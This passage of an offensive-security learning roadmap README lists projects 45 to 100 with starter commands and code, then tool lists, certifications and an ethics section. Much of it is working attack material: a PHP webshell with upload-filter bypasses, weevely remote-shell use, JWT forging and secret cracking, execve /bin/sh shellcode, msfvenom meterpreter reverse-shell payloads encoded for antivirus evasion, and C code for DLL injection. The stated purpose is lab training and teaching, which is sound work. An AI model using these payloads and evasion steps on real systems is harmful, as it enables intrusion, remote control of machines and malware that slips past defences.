**🖥️ Real Lab Targets:**
- 🌐 **PortSwigger Academy:** All free labs — designed for Burp Suite
- 🟦 **TryHackMe:** [Burp Suite: The Basics](https://tryhackme.com/room/burpsuitebasics)

---

#### Project 45: File Upload Vulnerability Exploitation

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Web App Exploitation |
| 🔧 **Tools** | Burp Suite · DVWA · weevely |

**💻 How to Start:**
```bash
# DVWA → File Upload section

# Create PHP webshell
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Bypass extension filter — rename
cp shell.php shell.php.jpg
# OR use double extension: shell.php.png

# Bypass MIME type check with Burp Suite:
# Intercept upload request → change Content-Type to image/jpeg

# Create a proper weevely shell
weevely generate password123 shell.php

# After upload, connect:
weevely http://192.168.1.10/uploads/shell.php password123

# Execute commands via weevely
:shell_php whoami
:file_ls /var/www/html
```

---

#### Project 46: IDOR & Broken Access Control Testing

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Web App Security / OWASP A01 |
| 🔧 **Tools** | Burp Suite · browser |

**Description:** Test for Insecure Direct Object Reference — access other users' data by modifying IDs, file names, and API parameters.

**💻 How to Start:**
```
# Common IDOR patterns to look for:
GET /api/user/1001/profile
GET /invoice/download?id=553
GET /document?file=contract_john.pdf

# Test by changing numeric IDs:
/api/user/1001/profile → /api/user/1002/profile

# IDOR in POST requests (Burp Repeater):
{"user_id": 1001, "action": "delete"} → {"user_id": 1, "action": "delete"}

# IDOR in JWT:
Decode JWT → change user_id → re-encode and resend

# Use Burp Suite Intruder to automate ID enumeration
# Look for different response sizes = different user data
```

**🖥️ Real Lab Targets:**
- 🌐 **PortSwigger:** [IDOR labs](https://portswigger.net/web-security/access-control/idor)
- 🟥 **HackTheBox:** `Bolt` · `Laboratory`

---

#### Project 47: JWT Token Exploitation

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Web App Security / Authentication |
| 🔧 **Tools** | jwt.io · jwt_tool · Burp Suite |

**💻 How to Start:**
```bash
# Install jwt_tool
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool && pip3 install -r requirements.txt

# Basic JWT analysis
python3 jwt_tool.py eyJ...token...

# Test for "alg:none" vulnerability
python3 jwt_tool.py eyJ...token... -X a

# Test for algorithm confusion (RS256 → HS256)
python3 jwt_tool.py eyJ...token... -X k -pk public_key.pem

# Brute force weak secret
python3 jwt_tool.py eyJ...token... -C -d /usr/share/wordlists/rockyou.txt

# Forge token if secret found
python3 jwt_tool.py eyJ...token... -T  # Tamper mode
# Change {"role":"user"} to {"role":"admin"}
```

---

#### Project 48: Android APK Reverse Engineering

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | Mobile Security |
| 🔧 **Tools** | apktool · jadx · MobSF |

**💻 How to Start:**
```bash
# Install tools
sudo apt install apktool

# Decompile APK with apktool
apktool d target.apk -o output_dir

# Decompile to Java with jadx
jadx -d java_output/ target.apk

# Look for hardcoded secrets
grep -r "password\|apikey\|token\|secret" output_dir/ --include="*.smali"
grep -r "http\|https" output_dir/

# Setup MobSF for automated analysis
docker pull opensecurity/mobile-security-framework-mobsf
docker run -it --rm -p 8000:8000 opensecurity/mobile-security-framework-mobsf
# Upload APK at http://localhost:8000
```

---

#### Project 49: API Security Testing

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | API Security |
| 🔧 **Tools** | Postman · Burp Suite · ffuf |

**Description:** Test REST and GraphQL APIs for BOLA, mass assignment, authentication bypass, and injection vulnerabilities — a major source of modern bug bounty findings.

**Roadmap:**
```
Week 1 — API Enumeration
  ├── [01] Set up OWASP crAPI (Completely Ridiculous API)
  ├── [02] Map all API endpoints with ffuf and Postman
  ├── [03] Test authentication and authorization on each endpoint
  └── [04] Check for BOLA (Broken Object Level Authorization)

Week 2 — Advanced API Attacks
  ├── [05] Test for Mass Assignment vulnerabilities
  ├── [06] GraphQL introspection and injection
  ├── [07] Rate limiting bypass and API key leakage
  └── [08] Document findings in OWASP API Top 10 format
```

**💻 How to Start:**
```bash
# Setup OWASP crAPI
docker-compose -f crapi-setup/docker-compose.yml up -d

# Enumerate API endpoints
ffuf -u http://localhost:8888/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt

# Test for BOLA (Broken Object Level Authorization)
GET /api/v1/user/1/orders
# Change 1 to 2, 3, 4...

# Test for Mass Assignment
POST /api/v1/user/register
{"username":"attacker","password":"pass","isAdmin":false}
# Add: "isAdmin":true → check if it sticks

# GraphQL introspection
curl -X POST http://localhost:4000/graphql \
  -H "Content-Type: application/json" \
  -d '{"query": "{__schema{types{name}}}"}'
```

---

#### Project 50: Network Forensics & Log Analysis

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🟡 Intermediate |
| ⏱️ **Time** | 1 Week |
| 🗂️ **Category** | Blue Team / Forensics |
| 🔧 **Tools** | Wireshark · tshark · ELK Stack |

**Description:** Analyze network captures and logs to detect attack patterns — understanding blue team detection improves your red team evasion skills.

**💻 How to Start:**
```bash
# Analyze a PCAP file for attack patterns
tshark -r capture.pcap -Y "http.request.method == POST"

# Detect port scans in traffic
tshark -r capture.pcap -z io,stat,0 | head -20

# Extract HTTP objects from PCAP
tshark -r capture.pcap --export-objects http,./extracted_files/

# Look for suspicious DNS queries (potential C2 / data exfil)
tshark -r capture.pcap -Y "dns.qry.type == 1" -T fields -e dns.qry.name

# Detect ARP spoofing
tshark -r capture.pcap -Y "arp.duplicate-address-detected"

# Practice with: malware-traffic-analysis.net (free PCAP challenges)
```

---

#### Projects 51–70: Quick Reference

| # | Project | Category | Time |
|---|---|---|---|
| 51 | **Web Cache Poisoning** — Poison CDN caches to serve malicious content to all users | Web App | 1 week |
| 52 | **HTTP Request Smuggling** — Desync frontend/backend HTTP processing for request injection | Web App | 1 week |
| 53 | **Docker Container Escape** — Escape Docker containers via socket exposure and capability abuse | Cloud/Container | 1 week |
| 54 | **Cloud Metadata SSRF (AWS/GCP/Azure)** — Steal IAM credentials via SSRF to cloud metadata endpoints | Cloud | 1 week |
| 55 | **Exploit Redis & NoSQL Databases** — Abuse unauthenticated Redis to write SSH keys; MongoDB injection | Database | 1 week |
| 56 | **Insecure Deserialization** — Exploit Java, PHP, and Python pickle deserialization for RCE | Web App | 1–2 weeks |
| 57 | **LDAP Enumeration & Injection** — Enumerate AD via LDAP and bypass authentication with injection | Active Directory | 1 week |
| 58 | **Subdomain Takeover** — Claim dangling DNS subdomains pointing to defunct cloud services | Recon/Cloud | 1 week |
| 59 | **Command Injection Exploitation** — OS command injection in web apps with manual and Commix automation | Web App | 1 week |
| 60 | **Exploit Development with Pwntools** — Python-based exploit scripting with checksec, cyclic, ROP gadgets | Binary Exploit | 2 weeks |
| 61 | **Golden Ticket Attack** — Forge Kerberos tickets with krbtgt hash for persistent domain access | Active Directory | 1 week |
| 62 | **WiFi Evil Twin Attack** — Set up a fake AP to capture WPA2 handshakes and enterprise credentials | Wireless | 1 week |
| 63 | **Social Engineering Campaign** — Full phishing campaign: OSINT → lure creation → delivery → C2 callback | Social Engineering | 2 weeks |
| 64 | **AS-REP Roasting** — Attack AD accounts without pre-authentication required | Active Directory | 3–5 days |
| 65 | **MSSQL Server Exploitation** — Exploit xp_cmdshell and linked servers for RCE via SQL Server | Database | 1 week |
| 66 | **Pass-the-Ticket (Silver/Golden)** — Forge and inject Kerberos tickets for lateral movement | Active Directory | 1 week |
| 67 | **XXE Injection** — XML External Entity injection for file disclosure and SSRF | Web App | 1 week |
| 68 | **Server-Side Template Injection** — SSTI in Jinja2, Twig, and FreeMarker for RCE | Web App | 1 week |
| 69 | **DNS Rebinding Attack** — Bypass same-origin policy to access internal services | Advanced Web | 1 week |
| 70 | **Wireless WPA Enterprise (PEAP) Attack** — Capture MSCHAPv2 credentials from enterprise WiFi | Wireless | 2 weeks |

---

## 🔴 Advanced Projects (71–85)

> **Goal:** Build elite-level skills in exploit development, AV evasion, and custom tooling.
> **Prerequisites:** Complete Intermediate section. Comfortable with Python/C, Windows internals, and AD environments.

---

#### Project 71: Custom Shellcode in x86 Assembly

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🔴 Advanced |
| ⏱️ **Time** | 2 Weeks |
| 🗂️ **Category** | Shellcode Development |
| 🔧 **Tools** | nasm · objdump · gdb |

**💻 How to Start:**
```nasm
; shell.asm — Linux x86 execve /bin/sh
BITS 32
section .text
global _start

_start:
    xor eax, eax
    push eax            ; null terminator
    push 0x68732f2f     ; "//sh"
    push 0x6e69622f     ; "/bin"
    mov ebx, esp        ; ptr to "/bin//sh"
    push eax
    push ebx
    mov ecx, esp        ; argv
    xor edx, edx        ; envp = NULL
    mov al, 11          ; execve syscall
    int 0x80
```
```bash
# Compile and extract shellcode bytes
nasm -f elf32 shell.asm -o shell.o
objdump -d shell.o | grep -Po '\\x[0-9a-f]{2}' | tr -d '\n'
```

---

#### Project 72: AV Evasion Techniques

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🔴 Advanced |
| ⏱️ **Time** | 2–3 Weeks |
| 🗂️ **Category** | Malware Evasion |
| 🔧 **Tools** | msfvenom · Veil · Donut · custom encoders |

**Roadmap:**
```
Week 1 — Understanding Detection
  ├── [01] Learn static vs dynamic analysis techniques
  ├── [02] Understand AV signature matching and heuristics
  ├── [03] Study AMSI (Antimalware Scan Interface) in Windows
  └── [04] Test msfvenom payloads — see how quickly they're caught

Week 2–3 — Evasion Techniques
  ├── [05] XOR encoding with custom keys
  ├── [06] Process injection — inject shellcode into legitimate processes
  ├── [07] AMSI bypass techniques
  ├── [08] Syscall-based shellcode execution (bypasses API hooks)
  └── [09] Reflective DLL injection
```

**💻 How to Start:**
```bash
# Basic msfvenom payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f exe -o shell.exe

# XOR encoder
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 \
  -e x64/xor -i 10 -f exe -o shell_xor.exe

# Veil framework
sudo apt install veil
veil  # Use Evasion module

# Check detection rate (no sharing with AV vendors)
# Upload to: antiscan.me
```

---

#### Project 73: Process Injection Techniques

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🔴 Advanced |
| ⏱️ **Time** | 2–3 Weeks |
| 🗂️ **Category** | Malware Development / Windows Internals |
| 🔧 **Tools** | C/C++ · Python ctypes |

**💻 How to Start:**
```c
// DLL Injection — inject a DLL into a running process
#include <windows.h>

int main() {
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, target_pid);
    LPVOID dllPath = VirtualAllocEx(hProcess, NULL, strlen(dll_path)+1,
                                     MEM_COMMIT, PAGE_READWRITE);
    WriteProcessMemory(hProcess, dllPath, dll_path, strlen(dll_path)+1, NULL);
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)LoadLibraryA, dllPath, 0, NULL);
    WaitForSingleObject(hThread, INFINITE);
    return 0;
}

// Also study: Process Hollowing, APC Injection, Thread Hijacking
// Resources: ired.team blog, Sektor7 malware development courses
```

---

#### Project 74: Return-Oriented Programming (ROP Chains)

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 🔴 Advanced |
| ⏱️ **Time** | 3–4 Weeks |
| 🗂️ **Category** | Advanced Binary Exploitation |
| 🔧 **Tools** | ROPgadget · pwntools · gdb-peda |

**💻 How to Start:**
```bash
# Install ROPgadget
pip3 install ROPgadget

# Find ROP gadgets in binary
ROPgadget --binary ./vuln
ROPgadget --binary ./vuln --rop

# Find /bin/sh string in libc
ROPgadget --binary /lib/x86_64-linux-gnu/libc.so.6 --string "/bin/sh"

# pwntools ROP automation
from pwn import *
elf = ELF('./vuln')
rop = ROP(elf)
rop.call('puts', [elf.got['puts']])
rop.call('main')
payload = b'A' * offset + rop.chain()

# ret2libc attack:
# 1. Leak libc base address via puts()
# 2. Calculate system() and "/bin/sh" offset
# 3. Return to system("/bin/sh")
```

---

#### Projects 75–85: Quick Reference

| # | Project | Category | Time |
|---|---|---|---|
| 75 | **Sliver / Havoc C2 Framework Operations** — Deploy and operate FOSS C2 frameworks for red team simulations | Red Team Ops | 2–3 weeks |
| 76 | **Port Knocking Backdoor** — Build a covert persistence mechanism with sequential port-based activation | Persistence | 1 week |
| 77 | **Heap Overflow Exploitation** — Exploit glibc heap internals (tcache poisoning, fastbin corruption) | Binary Exploit | 3–4 weeks |
| 78 | **Custom C2 Protocol over DNS** — Tunnel C2 communications over DNS TXT records to evade firewalls | Evasion/C2 | 2–3 weeks |
| 79 | **Attacking Azure AD / Entra ID** — Enumerate and exploit Azure AD misconfiguration (PRT, device join, app consent) | Cloud AD | 2–3 weeks |
| 80 | **Kerberos Delegation Attacks** — Abuse Unconstrained, Constrained, and Resource-Based Constrained Delegation | Active Directory | 2 weeks |
| 81 | **AMSI Bypass Techniques** — Patch AMSI in memory to run malicious PowerShell undetected | Evasion | 1–2 weeks |
| 82 | **Living Off the Land (LOLBins)** — Use native Windows binaries (certutil, mshta, regsvr32) for evasion | Evasion | 1–2 weeks |
| 83 | **Build a Ransomware Simulator** — Build an educational file encryption/decryption tool (lab only, never deploy) | Malware Dev | 2–3 weeks |
| 84 | **Heap Spray Exploitation** — Spray the heap to improve exploit reliability in web browsers | Binary Exploit | 2–3 weeks |
| 85 | **Build a Custom Encoder/Decoder** — Write a polymorphic shellcode encoder to evade signature-based detection | Malware Dev | 2 weeks |

---

## 💀 Expert Projects (86–100)

> **Goal:** APT-level simulation, 0-day research, and full kill-chain red team operations.
> **Prerequisites:** Complete all previous sections. These are real-world red team operator skills.

---

#### Project 86: APT Simulation — Full Kill Chain

| Field | Details |
|---|---|
| 🎯 **Difficulty** | 💀 Expert |
| ⏱️ **Time** | 4–6 Weeks |
| 🗂️ **Category** | Red Team Operations |
| 🔧 **Tools** | Sliver/Havoc C2 · BloodHound · Cobalt Strike (edu) |

**Description:** Simulate a complete Advanced Persistent Threat operation: initial access → persistence → lateral movement → data exfiltration → cleanup — all against a multi-machine lab.

**Roadmap:**
```
Week 1: Initial Access
  ├── Phishing campaign → malicious macro document delivery
  ├── C2 callback via HTTPS with domain fronting
  └── Establish beachhead with persistence

Week 2: Reconnaissance & Lateral Movement
  ├── Internal recon with BloodHound
  ├── Kerberoasting and credential harvesting
  └── Lateral movement to high-value targets

Week 3–4: Objectives & Exfiltration
  ├── Identify and access sensitive data
  ├── Stage and exfiltrate data via covert channel (DNS/HTTPS)
  └── Maintain persistence across reboots and credential changes

Week 5–6: Documentation
  ├── Full attack narrative write-up
  ├── TTPs mapped to MITRE ATT&CK framework
  └── Remediation recommendations
```

---

#### Projects 87–100: Quick Reference

| # | Project | Category | Time |
|---|---|---|---|
| 87 | **Custom C2 Framework from Scratch** — Build an implant, listener, and operator interface entirely in Python/C | C2 Dev | 6–8 weeks |
| 88 | **Adversarial Machine Learning Attacks** — Poison training data, bypass ML-based WAF/IDS with adversarial inputs | ML Security | 4–6 weeks |
| 89 | **Exploit a Real CVE from Scratch** — Take a recent CVE PoC, analyze it, weaponize it, and write an Impacket/MSF module | Exploit Dev | 4–6 weeks |
| 90 | **Build a SIEM + Red vs Blue Lab** — Run attacks from Kali and detect them in real-time via ELK Stack / Splunk | Full Cycle | 4–6 weeks |
| 91 | **Attacking Kubernetes Clusters** — Enumerate pods, escape containers, move laterally via service accounts | Cloud/K8s | 3–4 weeks |
| 92 | **Firmware Reverse Engineering** — Extract and analyze IoT firmware for hardcoded credentials and backdoors | IoT/Hardware | 4–6 weeks |
| 93 | **Browser Exploit Development** — Exploit a CVE in an old Chromium/Firefox build (type confusion, UAF) | Browser Exploit | 6–8 weeks |
| 94 | **RFID / NFC Cloning** — Clone access cards with Proxmark to bypass physical security (authorized tests only) | Physical | 2–3 weeks |
| 95 | **Red Team Automation with Python** — Build a full red team automation framework: recon → exploit → report | Automation | 6–8 weeks |
| 96 | **Hardware Hacking: Arduino BadUSB** — Program a Digispark as a HID attack device for physical access scenarios | Hardware | 1–2 weeks |
| 97 | **Bug Bounty on HackerOne/Bugcrowd** — Find and responsibly disclose a real vulnerability for a hall of fame or bounty | Bug Bounty | Ongoing |
| 98 | **Contribute to an Open Source Security Tool** — Submit a PR to Metasploit, Impacket, or BloodHound | Community | Ongoing |
| 99 | **Write a CVE** — Discover, document, and responsibly disclose a new vulnerability (CVE assignment) | Vuln Research | Ongoing |
| 100 | **Build Your Red Team Portfolio** — Compile all projects into a professional portfolio with writeups, tools, and a personal site | Career | Ongoing |

---

## 🧰 Essential Tools & Resources

```
RECONNAISSANCE          EXPLOITATION            POST-EXPLOITATION
━━━━━━━━━━━━━━━━━━     ━━━━━━━━━━━━━━━━━━━━   ━━━━━━━━━━━━━━━━━━━━
• Nmap                 • Metasploit             • Mimikatz
• Shodan               • SQLmap                 • BloodHound
• theHarvester         • Burp Suite             • CrackMapExec
• Maltego              • Exploit-DB             • Impacket Suite
• Recon-ng             • pwntools               • PowerSploit

C2 FRAMEWORKS           EVASION                 WORDLISTS
━━━━━━━━━━━━━━━━━━     ━━━━━━━━━━━━━━━━━━━━   ━━━━━━━━━━━━━━━━━━━━
• Cobalt Strike        • Veil Framework         • SecLists
• Covenant             • Shellter               • rockyou.txt
• Sliver               • Donut                  • CeWL (custom)
• Havoc                • Scarecrow              • Mentalist
• Brute Ratel          • pe2sh                  • CUPP
```

---

## 🏆 Certification Roadmap

```
BEGINNER                 INTERMEDIATE             ADVANCED
━━━━━━━━━━━━━━━━━━━━   ━━━━━━━━━━━━━━━━━━━━━   ━━━━━━━━━━━━━━━━━━━━━
CompTIA Security+  ──►  eJPT (eLearnSecurity) ──► OSCP (OffSec)
CompTIA Network+        eCPPTv2                    CRTO (Red Team Ops)
CompTIA Linux+          CEH (EC-Council)           CRTE (Red Team Expert)
                        PNPT (TCM Security)        OSED (Advanced Exploit)
                                                   OSEP (Evasion & Bypass)
```

---

## 📚 Learning Resources

### 🎯 Practice Platforms
- **[HackTheBox](https://www.hackthebox.com)** — Industry-standard CTF/pentest labs
- **[TryHackMe](https://www.tryhackme.com)** — Beginner-friendly guided learning
- **[PortSwigger Web Security Academy](https://portswigger.net/web-security)** — Best free web hacking training
- **[VulnHub](https://www.vulnhub.com)** — Downloadable vulnerable VMs
- **[PentesterLab](https://pentesterlab.com)** — Web vulnerability training

### 📖 Essential Books
| Title | Author | Focus |
|---|---|---|
| The Hacker Playbook 3 | Peter Kim | Penetration Testing |
| Penetration Testing | Georgia Weidman | Fundamentals |
| Red Team Development and Operations | Joe Vest & James Tubberville | Red Teaming |
| The Web Application Hacker's Handbook | Stuttard & Pinto | Web Security |
| Hacking: The Art of Exploitation | Jon Erickson | Binary Exploitation |
| Windows Internals | Russinovich et al | Windows Depth |

### 🎬 YouTube Channels
- **IppSec** — HackTheBox walkthroughs
- **John Hammond** — CTF & malware analysis
- **TCM Security** — Practical ethical hacking
- **The Cyber Mentor** — Red team techniques
- **LiveOverflow** — Low-level hacking & CTF

### 🌐 Communities
- **r/netsec** — Cybersecurity research
- **Hack The Box Discord** — Active community
- **DEFCON Groups** — Local security meetups
- **OWASP Chapters** — Application security

---

## ⚖️ Legal & Ethical Guidelines

```
✅ ALWAYS DO:                           ❌ NEVER DO:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━   ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
• Get written authorization             • Scan systems you don't own
• Use isolated lab environments         • Exploit production systems
• Practice on legal platforms (HTB)     • Share exploits irresponsibly
• Report vulnerabilities responsibly    • Use skills for unauthorized access
• Follow bug bounty program rules       • Deploy malware outside your lab
• Comply with local laws                • Ignore terms of service
```

> **Remember:** Great red teamers are defined not just by their technical skill, but by their **integrity and professionalism**. Unauthorized hacking is illegal under the **CFAA** and equivalent laws worldwide. Use your powers for good. 🔴

---

## 🤝 Contributing

Contributions are welcome! If you have additional project ideas, better guides, updated tools, or corrections:

```bash
git clone https://github.com/vamanparmar/red-team-arsenal.git
cd red-team-arsenal
git checkout -b my-contribution
# Make your changes
git commit -m "Add: [description]"
git push origin my-contribution
# Open a Pull Request
```

Please open a pull request or issue with:
- Additional project ideas
- Better how-to guides or starter code
- Updated tools or commands
- Corrections or improvements

---

## 👤 About the Author

<div align="center">

```
  ██╗   ██╗ █████╗ ███╗   ███╗ █████╗ ███╗   ██╗
  ██║   ██║██╔══██╗████╗ ████║██╔══██╗████╗  ██║
  ██║   ██║███████║██╔████╔██║███████║██╔██╗ ██║
  ╚██╗ ██╔╝██╔══██║██║╚██╔╝██║██╔══██║██║╚██╗██║
   ╚████╔╝ ██║  ██║██║ ╚═╝ ██║██║  ██║██║ ╚████║
    ╚═══╝  ╚═╝  ╚═╝╚═╝     ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝
              P  A  R  M  A  R
```

</div>

<table>
<tr>
<td width="58%" valign="top">

### Hi, I'm Vaman Parmar 👋

I'm a **Computer Engineering student** on a mission to master offensive security from the ground up — one lab, one exploit, one write-up at a time.

This repository is my **public learning journal**. Every one of these 100 projects represents a real skill I've researched, broken down, and documented so that **other students can follow the same path** without having to piece it all together from scratch.

> *"The best way to learn hacking is to just start hacking — ethically, in a lab, one project at a time."*

**What drives me:**
- 🔬 Breaking things to understand how they truly work
- 🧠 Turning textbook theory into real hands-on lab practice
- 📖 Documenting everything so others don't start from zero
- 🏆 Chasing certifications: `eJPT` → `PNPT` → `OSCP`
- 🤝 Contributing to the open-source security community

**Currently working on:**
```
▓▓▓▓▓▓▓▓▓▓░░░░░░░░░░  Projects 1–10 Complete
▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒  Beginner Phase: In Progress
░░░░░░░░░░░░░░░░░░░░  Intermediate & Advanced: Coming Soon
```

</td>
<td width="42%" valign="top" align="center">

<br>

### 🌐 Connect With Me

<br>

[![LinkedIn](https://img.shields.io/badge/LinkedIn-Vaman%20Parmar-0A66C2?style=for-the-badge&logo=linkedin&logoColor=white)](https://www.linkedin.com/in/vaman-parmar-ab3b84312/)

[![GitHub](https://img.shields.io/badge/GitHub-vamanparmar-181717?style=for-the-badge&logo=github&logoColor=white)](https://github.com/vamanparmar)

[![Twitter/X](https://img.shields.io/badge/Twitter%2FX-vaman__parmar-000000?style=for-the-badge&logo=x&logoColor=white)](https://x.com/vaman_parmar)

[![Email](https://img.shields.io/badge/Email-vamanparmar8%40gmail.com-D14836?style=for-the-badge&logo=gmail&logoColor=white)](mailto:vamanparmar8@gmail.com)

<br>

---

### 📊 GitHub Stats

![Vaman's GitHub Stats](https://github-readme-stats.vercel.app/api?username=vamanparmar&show_icons=true&theme=dark&title_color=ff0000&icon_color=ff0000&hide_border=true)

![Top Languages](https://github-readme-stats.vercel.app/api/top-langs/?username=vamanparmar&layout=compact&theme=dark&title_color=ff0000&hide_border=true)

</td>
</tr>
</table>

---

<div align="center">

### 🔴 Support This Project

*If this roadmap helped you on your red team journey, consider:*

⭐ **Starring this repo** — it helps other students find it
🍴 **Forking it** — make it your own learning journal
🐛 **Opening issues** — suggest new projects or improvements
📢 **Sharing it** — help the next aspiring red teamer

---

**Built with ❤️ and lots of ☕ by [Vaman Parmar](https://github.com/vamanparmar)**

*"Hack the planet — ethically."* 🔴

![Profile Views](https://komarev.com/ghpvc/?username=vamanparmar&color=red&style=for-the-badge&label=Profile+Views)
![Last Commit](https://img.shields.io/github/last-commit/vamanparmar/red-team-arsenal?style=for-the-badge&color=red)

</div>
